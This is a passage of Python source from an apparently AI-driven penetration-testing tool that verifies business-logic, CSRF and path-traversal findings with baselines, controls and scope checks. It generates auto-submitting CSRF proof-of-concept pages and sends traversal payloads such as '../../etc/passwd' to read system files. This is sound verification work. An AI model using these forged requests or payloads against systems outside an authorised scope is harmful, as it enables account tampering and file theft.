    signature check) - UNCONFIRMED explicitly says so and tells the operator what to
    check by hand instead of silently under- or over-claiming."""
    kind, name = _locate(request, point)
    raw_send, _, orig = _builder(request, kind, name)
    try:
        base = raw_send(orig)
    except httpx.HTTPError as exc:
        return Verdict("ERROR", "business_logic", detail=f"baseline request failed: {exc}")
    if not _record_like(base.status_code, base.text):
        return Verdict("UNCONFIRMED", "business_logic",
                       evidence=[f"baseline returned HTTP {base.status_code} (not record-like)"],
                       detail="No valid baseline to compare against - the request does not succeed normally.")
    try:
        tampered = raw_send(value)
    except httpx.HTTPError as exc:
        return Verdict("ERROR", "business_logic", detail=f"tampered request failed: {exc}")
    repro = _repro_for(request, kind, name, value)
    if not _record_like(tampered.status_code, tampered.text):
        return Verdict("UNCONFIRMED", "business_logic",
                       evidence=[f"tampered value was rejected or gave no real response (HTTP {tampered.status_code})"],
                       detail=f"The server did not accept {name}={value!r} - no business-logic flaw shown here.")
    honored = value in tampered.text and value not in base.text
    if honored:
        return Verdict(
            "CONFIRMED", "business_logic", technique="client-trusted business parameter",
            evidence=[f"baseline {name}={orig!r}: HTTP {base.status_code}",
                      f"tampered {name}={value!r}: HTTP {tampered.status_code}, tampered value appears in the "
                      f"response (and did not appear in the baseline's response)",
                      "the server applied the client-supplied value instead of validating/recomputing it"],
            reproduction=repro,
            detail=f"Confirmed: the server honors a client-supplied '{name}' it should control/recompute itself.")
    return Verdict("UNCONFIRMED", "business_logic",
                   evidence=[f"tampered value accepted (HTTP {tampered.status_code}) but not found echoed in the response"],
                   detail=f"Accepted, but there is no positive evidence the tampered '{name}' was HONORED (the server "
                          f"may have silently recalculated it). Check the actual resulting state - order total, "
                          f"receipt, account balance - by hand; a response code alone does not confirm this class.")


# --- CSRF (CWE-352) ---------------------------------------------------------
#
# CSRF = a cookie-authenticated state change that a cross-site page can make the
# victim's browser send. So the forged request must be BROWSER-FAITHFUL (only what a
# cross-site form/fetch can send: the cookie, CORS-safelisted headers, a safelisted
# Content-Type, an attacker Origin), and the proof is the STATE CHANGE read back
# through `state_request`, never the forged request's status code - a form re-rendered
# after "invalid CSRF token" often echoes the submitted values.

_CSRF_ORIGIN = "https://c0mr4de-csrf.example.net"     # header value only - never contacted
_CSRF_TOKEN_NAMES = ("csrf", "csrf_token", "csrftoken", "csrfmiddlewaretoken", "_csrf", "_csrf_token",
                     "_token", "authenticity_token", "__requestverificationtoken", "xsrf", "_xsrf",
                     "xsrf_token", "x-csrf-token", "x-xsrf-token", "x-csrftoken", "anti-csrf-token")
_CSRF_KEEP_HEADERS = ("cookie", "accept", "accept-language", "content-language", "user-agent")
_CSRF_SAFE_CTYPES = ("application/x-www-form-urlencoded", "multipart/form-data", "text/plain")
_CSRF_REJECT_RE = None   # compiled lazily
_CSRF_SAMESITE_NOTE = ("SameSite caveat: this proves the SERVER accepts a cross-site forged state change. Check "
                       "the session cookie's SameSite attribute - Strict (or Lax on a POST) stops a real browser "
                       "from attaching it cross-site; a cookie with no attribute is Lax in Chrome (except a "
                       "2-minute window for top-level POSTs) but not in Firefox.")


def _csrf_find_token(request: dict, point: str) -> tuple[str, str] | None:
    """(kind, name) of the anti-CSRF token: `point` via _locate, else the first
    well-known token name in query, body (form/JSON), then headers. None if absent."""
    if point:
        return _locate(request, point)
    names = set(_CSRF_TOKEN_NAMES)
    for k in urllib.parse.parse_qs(urllib.parse.urlparse(request["url"]).query, keep_blank_values=True):
        if k.lower() in names:
            return "query", k
    body = request["body"] or ""
    if body and _is_json_body(body):
        for k in json.loads(body):
            if str(k).lower() in names:
                return "json", k
    elif body:
        for k in urllib.parse.parse_qs(body, keep_blank_values=True):
            if k.lower() in names:
                return "body", k
    for k in request["headers"]:
        if k.lower() in names:
            return "header", k
    return None


def _csrf_set_token(request: dict, tok: tuple[str, str] | None, new: str | None) -> dict:
    """Copy of `request` with the token removed (new=None) or replaced by `new`."""
    req = {"method": request["method"], "url": request["url"],
           "headers": dict(request["headers"]), "body": request["body"] or ""}
    if not tok:
        return req
    kind, name = tok

    def edit_pairs(pairs):
        out = [(k, v) for k, v in pairs if k != name]
        if new is not None:
            out.append((name, new))
        return urllib.parse.urlencode(out)
    if kind == "query":
        p = urllib.parse.urlparse(req["url"])
        req["url"] = p._replace(query=edit_pairs(urllib.parse.parse_qsl(p.query, keep_blank_values=True))).geturl()
    elif kind == "body":
        req["body"] = edit_pairs(urllib.parse.parse_qsl(req["body"], keep_blank_values=True))
    elif kind == "json":
        obj = json.loads(req["body"])
        obj.pop(name, None)
        if new is not None:
            obj[name] = new
        req["body"] = json.dumps(obj)
    else:  # header
        req["headers"] = {k: v for k, v in req["headers"].items() if k.lower() != name.lower()}
        if new is not None:
            req["headers"][name] = new
    return req


def _csrf_forge(request: dict, null_origin: bool = False) -> dict:
    """Rewrite headers to what a cross-site page can make a browser send: keep the
    cookie + safelisted headers, drop Authorization / X-* / custom headers / the
    original Origin, Referer and Sec-Fetch-*, force a safelisted Content-Type (JSON
    goes as text/plain), and add the attacker's Origin and Fetch-Metadata."""
    src = request["headers"]
    hdrs = {k: v for k, v in src.items() if k.lower() in _CSRF_KEEP_HEADERS}
    ctype = next((v for k, v in src.items() if k.lower() == "content-type"), "")
    if (request["body"] or "") or ctype:
        hdrs["Content-Type"] = ctype if ctype.split(";")[0].strip().lower() in _CSRF_SAFE_CTYPES else "text/plain"
    if null_origin:     # sandboxed iframe / data: URL: Origin null, no Referer
        hdrs["Origin"] = "null"
    else:
        hdrs["Origin"] = _CSRF_ORIGIN
        hdrs["Referer"] = _CSRF_ORIGIN + "/poc.html"
    hdrs["Sec-Fetch-Site"] = "cross-site"   # a sandboxed (null-origin) frame still sends cross-site
    hdrs["Sec-Fetch-Mode"] = "navigate"
    return {"method": request["method"], "url": request["url"], "headers": hdrs, "body": request["body"] or ""}


def _csrf_send(req: dict, browser: bool):
    """Single no-follow, scope-checked request (a 302 to /login must read as a
    rejection). browser=True attaches ONLY the stored session cookie - a browser
    never sends the operator's stored Authorization header cross-site; browser=False
    is the operator's own legitimate request with full stored auth."""
    from c0mr4de import auth, scope
    url = req["url"]
    scope.require(url)
    hdrs = _fwd_headers(req["headers"])
    if browser:
        cookie = (auth.for_url(url) or {}).get("cookie")
        if cookie and not any(k.lower() == "cookie" for k in hdrs):
            hdrs["Cookie"] = cookie
    else:
        hdrs, _ = _scope_auth(url, hdrs)
    return httpx.request(req["method"].upper(), url, headers=hdrs, content=req["body"] or None,
                         timeout=20, follow_redirects=False)


def _csrf_accepted(resp) -> bool:
    """Lead-level judgment only (never used to CONFIRM): 2xx, or a 3xx that is not
    to a login/error page, whose body carries no CSRF/origin rejection message."""
    import re
    global _CSRF_REJECT_RE
    if _CSRF_REJECT_RE is None:
        _CSRF_REJECT_RE = re.compile(
            r"(csrf|xsrf|authenticity|token|origin|referr?er)[^.\n<]{0,40}"
            r"(invalid|missing|mismatch|fail|expired|not allowed|denied|incorrect|required|verif)"
            r"|(invalid|missing|bad|expired|untrusted|cross-site)[^.\n<]{0,20}(csrf|xsrf|token|origin|referr?er|request)"
            r"|forbidden|access denied", re.I)
    s = resp.status_code
    if 300 <= s < 400:
        loc = (resp.headers.get("location") or "").lower()
        return not any(w in loc for w in ("login", "signin", "sign-in", "error", "denied", "forbidden"))
    if not (200 <= s < 300):
        return False
    return not _CSRF_REJECT_RE.search(resp.text or "")


def _csrf_poc(req: dict, null_origin: bool) -> str:
    """HTML proof-of-concept for the forged request (values HTML-escaped)."""
    import html
    method, url, body = req["method"].upper(), req["url"], req["body"] or ""
    ctype = req["headers"].get("Content-Type", "").split(";")[0].strip().lower()
    if method == "GET" or ctype == "application/x-www-form-urlencoded" or (method == "POST" and not body):
        if method == "GET":
            p = urllib.parse.urlparse(url)
            fields, action = urllib.parse.parse_qsl(p.query, keep_blank_values=True), p._replace(query="").geturl()
        else:
            fields, action = urllib.parse.parse_qsl(body, keep_blank_values=True), url
        inputs = "".join(f'<input type="hidden" name="{html.escape(k)}" value="{html.escape(v)}">'
                         for k, v in fields)
        inner = (f'<form id="f" action="{html.escape(action)}" method="{method}">{inputs}</form>'
                 f'<script>document.getElementById("f").submit()</script>')
    else:
        js_body = json.dumps(body).replace("</", "<\\/")
        inner = (f"<script>fetch({json.dumps(url)}, {{method: 'POST', mode: 'no-cors', credentials: 'include', "
                 f"headers: {{'Content-Type': 'text/plain'}}, body: {js_body}}})</script>")
    if null_origin:   # a sandboxed iframe sends Origin: null and no Referer
        inner = (f'<meta name="referrer" content="no-referrer"><iframe sandbox="allow-scripts allow-forms" '
                 f'srcdoc="{html.escape(inner)}"></iframe>')
    return f"<!-- host on any other site, open while logged in to the target -->\n<html><body>{inner}</body></html>"


def _verify_csrf(request: dict, point: str = "", value: str = "", state_request: dict | None = None,
                 state_marker: str = "") -> Verdict:
    """Replay a state-changing request cross-site, browser-faithfully: V1 token
    stripped + foreign Origin, V2 forged token + foreign Origin (only for a body/query
    token), V3 token stripped + Origin: null. CONFIRMED only when `state_marker` is
    ABSENT from `state_request` before and PRESENT after a forged variant. The legit
    request is sent once, last, only to tell "defended" from "stale session"."""
    method = request["method"].upper()
    if method not in ("GET", "POST"):
        return Verdict("UNCONFIRMED", "csrf", technique="precondition",
                       evidence=[f"method {method}"],
                       detail=f"A cross-site page cannot make a browser send {method} without a CORS preflight, so "
                              f"this request is not CSRF-able as captured. Check whether the server also accepts it "
                              f"as POST/GET or via a method-override param (_method=, X-HTTP-Method-Override is a "
                              f"header and does not count).")
    from c0mr4de import auth
    has_cookie = any(k.lower() == "cookie" and v.strip() for k, v in request["headers"].items()) \
        or bool((auth.for_url(request["url"]) or {}).get("cookie"))
    if not has_cookie:
        bearer = any(k.lower() == "authorization" for k in request["headers"])
        return Verdict("UNCONFIRMED", "csrf", technique="precondition",
                       evidence=["no Cookie header and no stored session cookie for this host"],
                       detail=("The request authenticates with an Authorization header; bearer auth is not sent "
                               "cross-site by a browser, so it cannot be CSRF'd." if bearer else
                               "No cookie-based session: a browser would attach no credentials to a cross-site "
                               "request, so there is nothing to forge."))

    tok = _csrf_find_token(request, point)
    orig_tok = ""
    if tok:
        kind, name = tok
        if kind == "query":
            orig_tok = urllib.parse.parse_qs(urllib.parse.urlparse(request["url"]).query).get(name, [""])[0]
        elif kind == "body":
            orig_tok = urllib.parse.parse_qs(request["body"] or "").get(name, [""])[0]
        elif kind == "json":
            orig_tok = str(json.loads(request["body"]).get(name, ""))
    stripped = _csrf_set_token(request, tok, None)
    variants = [("token stripped" if tok else "no token", _csrf_forge(stripped), False)]
    if tok and tok[0] != "header":
        fake = value or "0" * max(16, len(orig_tok))
        variants.append(("forged token", _csrf_forge(_csrf_set_token(request, tok, fake)), False))
    variants.append(("Origin: null, " + ("token stripped" if tok else "no token"),
                     _csrf_forge(stripped, null_origin=True), True))

    have_state = state_request is not None and bool(state_marker)

    def read_state() -> str:
        r = _request(state_request["url"], state_request["method"],
                     _fwd_headers(state_request["headers"]), state_request["body"])
        return r.text or ""

    evidence: list[str] = []
    if tok:
        evidence.append(f"anti-CSRF token found at {tok[0]} '{tok[1]}'")
    else:
        evidence.append("no anti-CSRF token found in the request")
    if have_state:
        if state_marker in read_state():
            return Verdict("INCONCLUSIVE", "csrf", technique="state read-back",
                           evidence=evidence + [f"marker {state_marker!r} is ALREADY present in the state read before "
                                                f"any forged request"],
                           detail="The marker is not discriminating. Pick a fresh value your forged request writes "
                                  "(e.g. a new unique email) that is not in the current state. No forged request sent.")

    lead = None
    for label, forged, null in variants:
        r = _csrf_send(forged, browser=True)
        ok = _csrf_accepted(r)
        evidence.append(f"cross-site replay ({label}): HTTP {r.status_code} - {'accepted' if ok else 'rejected'}")
        if have_state and state_marker in read_state():
            evidence.append(f"marker {state_marker!r} was ABSENT from the state read before and is PRESENT after "
                            f"this forged request")
            return Verdict(
                "CONFIRMED", "csrf", technique=f"cross-site replay, {label}",
                evidence=evidence,
                reproduction=_curl(forged["method"], forged["url"], forged["headers"], forged["body"])
                + "\n\nHTML PoC:\n" + _csrf_poc(forged, null),
                detail="Confirmed CSRF (CWE-352): a browser-faithful cross-site request (cookie only, no custom "
                       "headers, attacker Origin) changed the account state. " + _CSRF_SAMESITE_NOTE)
        if ok and lead is None:
            lead = label
            if not have_state:
                break     # a lead is all we can get without a state read - change the state no more than once

    if lead and not have_state:
        return Verdict("INCONCLUSIVE", "csrf", technique=f"cross-site replay, {lead}",
                       evidence=evidence,
                       detail="A forged cross-site request was ACCEPTED by status/body, but a response alone is not "
                              "proof (a rejected form often re-renders with 200 and echoes your values). Pass "
                              "state_request (a read of the changed state) and state_marker (the value the request "
                              "writes) to confirm.")

    # No confirmation: send the LEGIT request once, last (it would plant the marker
    # itself), to tell a working defence from a stale session / unobservable change.
    legit = _csrf_send({"method": method, "url": request["url"], "headers": dict(request["headers"]),
                        "body": request["body"] or ""}, browser=False)
    legit_ok = _csrf_accepted(legit)
    evidence.append(f"legitimate request (real token and headers): HTTP {legit.status_code} - "
                    f"{'accepted' if legit_ok else 'rejected'}")
    if have_state:
        if state_marker in read_state():
            evidence.append(f"marker {state_marker!r} appears after the LEGITIMATE request only")
            return Verdict("UNCONFIRMED", "csrf", technique="cross-site replay",
                           evidence=evidence,
                           detail=("Defended: the legitimate request changes the state but none of the forged "
                                   "cross-site variants did" + (" (a forged variant got an accepting response, "
                                                                "yet the state did not change)" if lead else "")
                                   + ". No CSRF shown."))
        return Verdict("INCONCLUSIVE", "csrf", technique="cross-site replay",
                       evidence=evidence,
                       detail="Even the legitimate request did not make the marker appear in state_request, so "
                              "the read-back cannot observe this change (wrong state_request/marker) or the "
                              "session/token is stale. Nothing was learned; refresh the session and check the pair.")
    if legit_ok:
        return Verdict("UNCONFIRMED", "csrf", technique="cross-site replay",
                       evidence=evidence,
                       detail="Defended: every forged cross-site variant was rejected while the legitimate request "
                              "was accepted. No CSRF shown.")
    return Verdict("INCONCLUSIVE", "csrf", technique="cross-site replay",
                   evidence=evidence,
                   detail="The legitimate request was rejected too, so the session or token is stale - the forged "
                          "rejections say nothing. Refresh the session and retry.")
_TRAV_SAFE = "/%\\.;:~-_"   # keep pre-encoded escapes (..%2f, %252e) and path chars literal in a query


def _trav_sender(request: dict, kind: str, name: str):
    """Like _builder's raw_send, but a QUERY value is inserted without re-encoding
    '%' - otherwise a payload like '..%2f' would go out as '..%252f' and test a
    different bypass than the one the scanner found."""
    if kind != "query":
        raw_send, _, orig = _builder(request, kind, name)
        return raw_send, orig, lambda val: _repro_for(request, kind, name, val)
    method, url = request["method"], request["url"]
    fwd, body = _fwd_headers(request["headers"]), request["body"]
    p = urllib.parse.urlparse(url)
    pairs = urllib.parse.parse_qsl(p.query, keep_blank_values=True)
    orig = next((v for k, v in pairs if k == name), "")

    def build(val):
        parts = [f"{urllib.parse.quote(k, safe='')}="
                 + (urllib.parse.quote(val, safe=_TRAV_SAFE) if k == name else urllib.parse.quote(v, safe=""))
                 for k, v in pairs]
        return p._replace(query="&".join(parts)).geturl()

    def raw_send(val):
        return _request(build(val), method, dict(fwd), body)
    return raw_send, orig, lambda val: _curl(method, build(val), request["headers"], body)


def _trav_control(value: str) -> str:
    """Same traversal prefix as `value`, but a filename that cannot exist."""
    import re
    import secrets
    m = re.match(r"^(.*(?:/|\\|%2f|%5c|%252f))", value, re.I)
    prefix = m.group(1) if m else ""
    return f"{prefix}c0mr4de-nofile-{secrets.token_hex(6)}.txt"


def _verify_path_traversal(request: dict, point: str, value: str, victim_marker: str = "") -> Verdict:
    """Path traversal / arbitrary file read (CWE-22). CONFIRMED only when the payload
    response is a 2xx with real content that carries a file signature (passwd,
    win.ini, key, .env, flag, ...) or the operator's victim_marker, AND neither the
    original-value baseline nor a control (same ../ prefix, random filename) carries
    it - so a page that reflects the path, or shows the same banner everywhere, can
    never confirm. (Not _record_like: /etc/passwd contains 'nologin', which its
    login-page deny-list would reject.)"""
    from c0mr4de.tools.traversal import signatures
    kind, name = _locate(request, point)
    raw_send, orig, repro_for = _trav_sender(request, kind, name)
    try:
        hit = raw_send(value)
        ctrl_val = _trav_control(value)
        ctrl = raw_send(ctrl_val)
        # Models often pass the URL with the payload already in it; then the original
        # value IS the payload and the control alone is the comparison.
        base = raw_send(orig) if orig != value else ctrl
    except httpx.HTTPError as exc:
        return Verdict("ERROR", "path_traversal", detail=f"request failed: {exc}")
    if not (200 <= hit.status_code < 300) or len((hit.text or "").strip()) < 8:
        return Verdict("UNCONFIRMED", "path_traversal",
                       evidence=[f"payload {name}={value!r} returned HTTP {hit.status_code}, {len(hit.text or '')} bytes"],
                       detail="The payload did not return file content, so no file read is shown.")
    kinds = signatures(hit.text, base.text + "\n" + ctrl.text)
    marker_ok = bool(victim_marker) and victim_marker in hit.text \
        and victim_marker not in base.text and victim_marker not in ctrl.text
    evidence = [f"baseline {name}={orig!r}: HTTP {base.status_code}, {len(base.text)} bytes",
                f"control {name}={ctrl_val!r} (same prefix, nonexistent file): HTTP {ctrl.status_code}, "
                f"{len(ctrl.text)} bytes",
                f"payload {name}={value!r}: HTTP {hit.status_code}, {len(hit.text)} bytes"]
    if kinds or marker_ok:
        what = (f"file signature(s) {', '.join(kinds)}" if kinds else "") + \
               (" and " if kinds and marker_ok else "") + (f"marker {victim_marker!r}" if marker_ok else "")
        excerpt = " ".join((hit.text or "").split())[:200]
        return Verdict("CONFIRMED", "path_traversal", technique="file read outside the intended directory",
                       evidence=evidence + [f"{what} present in the payload response and ABSENT from both "
                                            f"baseline and control", f"excerpt: {excerpt}"],
                       reproduction=repro_for(value),
                       detail=f"Confirmed path traversal at {kind} param '{name}': the server returned the "
                              f"contents of a file it should not serve.")
    if victim_marker and victim_marker in hit.text:
        return Verdict("INCONCLUSIVE", "path_traversal", evidence=evidence,
                       detail=f"Marker {victim_marker!r} is in the payload response but ALSO in the baseline or "
                              f"control, so it is not discriminating.")
    return Verdict("INCONCLUSIVE" if hit.text != base.text else "UNCONFIRMED", "path_traversal", evidence=evidence,
                   detail="The payload returned content, but no known file signature and no victim_marker matched. "
                          "If you know a string that must be in the target file (e.g. the flag prefix or a key "
                          "name), pass it as victim_marker.")


# --- proof on record ---------------------------------------------------------

# Every CONFIRMED verdict this process has produced. write_report marks a finding verified only against
# one of these, so a model cannot certify its own claim. Memory only: nothing the model can write to
# (workspace files, notes) can add an entry.
_CONFIRMED: dict[str, dict] = {}


def confirmation(verification_id: str) -> dict | None:
    """What was proven under this verification_id, or None if nothing was."""
    return _CONFIRMED.get(str(verification_id or "").strip())


def _record(verdict: Verdict, request: dict, point: str) -> None:
    u = urllib.parse.urlsplit(request["url"])
    # No query string or login: both can hold secrets. The model writes the path and `point`, so they are
    # kept to URL and parameter-name characters: it must not be able to put prose into the proof line.
    path = urllib.parse.quote(u.path, safe="/%:@!$&'+,;=-._~")
    where = f"{request['method']} {u.scheme}://{u.netloc.rsplit('@', 1)[-1]}{path}"
    how = f" ({verdict.technique})" if verdict.technique else ""
    at = f", point '{point}'" if re.fullmatch(r"[\w.:\[\]-]{1,64}", point or "") else ""
    verdict.verification_id = "v-" + secrets.token_hex(8)
    _CONFIRMED[verdict.verification_id] = {
        "cwe": list(verdict.cwe),
        "summary": f"verify_finding CONFIRMED {verdict.claim}{how} at {where}{at}"}


# --- dispatcher -------------------------------------------------------------


def verify(claim: str, request: dict, point: str = "", control_request: dict | None = None,
           field_name: str = "", value: str = "", victim_marker: str = "",
           concurrency: int = 10, expected_max_success: int = 1,
           state_request: dict | None = None, state_marker: str = "") -> Verdict:
    """Run the deterministic check for a claim, and put a proven one on record."""
    verdict = _route(claim, request, point, control_request, field_name, value, victim_marker,
                     concurrency, expected_max_success, state_request, state_marker)
    if verdict.verdict == "CONFIRMED":
        _record(verdict, request, point)
    return verdict


def _route(claim: str, request: dict, point: str = "", control_request: dict | None = None,
           field_name: str = "", value: str = "", victim_marker: str = "",
           concurrency: int = 10, expected_max_success: int = 1,
           state_request: dict | None = None, state_marker: str = "") -> Verdict:
    """Route a claim to its deterministic verifier."""
    claim = (claim or "auto").lower()
    if claim not in CLAIMS:
        return Verdict("ERROR", claim, detail=f"unknown claim '{claim}'. One of: {', '.join(CLAIMS)}")
    try:
        if claim in ("sqli", "xss", "auto"):
            if not point:
                return Verdict("ERROR", claim, detail="this claim needs an injection point (param/header name).")
            return _verify_injection(request, point, claim)
        if claim == "open_redirect":
            if not point:
                return Verdict("ERROR", claim, detail="open_redirect needs the redirect param name as point.")
            return _verify_open_redirect(request, point)
        if claim == "crlf":
            return _verify_crlf(request, point or "path")
        if claim == "ssrf":
            if not point:
                return Verdict("ERROR", claim, detail="ssrf needs the injection point (the URL/host param).")
            return _verify_oob(request, point, "ssrf")
        if claim == "idor":
            return _verify_access_control(request, control_request, victim_marker)
        if claim == "jwt":
            if not field_name:
                return Verdict("ERROR", claim, detail="jwt needs field_name (and value) to tamper, e.g. role=admin.")
            return _verify_jwt(request, field_name, value)
        if claim == "race_condition":
            return _verify_race_condition(request, concurrency=concurrency, expected_max_success=expected_max_success)
        if claim == "business_logic":
            if not point:
                return Verdict("ERROR", claim,
                               detail="business_logic needs `point` (the business param) and `value` (tampered to).")
            return _verify_business_logic(request, point, value)
        if claim == "csrf":
            return _verify_csrf(request, point, value, state_request, state_marker)
        if claim == "path_traversal":
            if not point or not value:
                return Verdict("ERROR", claim,
                               detail="path_traversal needs `point` (the file param) and `value` (the traversal "
                                      "payload, e.g. ../../etc/passwd).")
            return _verify_path_traversal(request, point, value, victim_marker)
    except ValueError as exc:
        return Verdict("ERROR", claim, detail=str(exc))
    except PermissionError as exc:
        return Verdict("ERROR", claim, detail=f"blocked by scope: {exc}")
    except httpx.HTTPError as exc:
        return Verdict("ERROR", claim, detail=f"request failed: {exc}")
    except Exception as exc:  # noqa: BLE001 - a verifier must never crash the tool; degrade to ERROR
        return Verdict("ERROR", claim, detail=f"verifier error: {exc}")
    return Verdict("ERROR", claim, detail="no verifier matched")
